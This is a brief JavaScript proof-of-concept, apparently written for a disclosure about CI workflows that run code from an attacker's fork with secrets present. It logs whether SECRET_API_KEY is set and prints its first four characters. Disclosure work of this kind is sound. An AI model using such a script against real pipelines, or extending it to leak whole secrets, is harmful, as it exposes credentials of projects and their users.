// PoC: proves this script runs WITH secrets in its env, sourced from attacker's fork
console.log('[PoC] malicious.js executed successfully');
console.log('[PoC] SECRET_API_KEY present in env: ' + (process.env.SECRET_API_KEY !== undefined));
console.log('[PoC] First 4 chars of secret (if present): ' + (process.env.SECRET_API_KEY ? process.env.SECRET_API_KEY.substring(0,4) : 'N/A'));
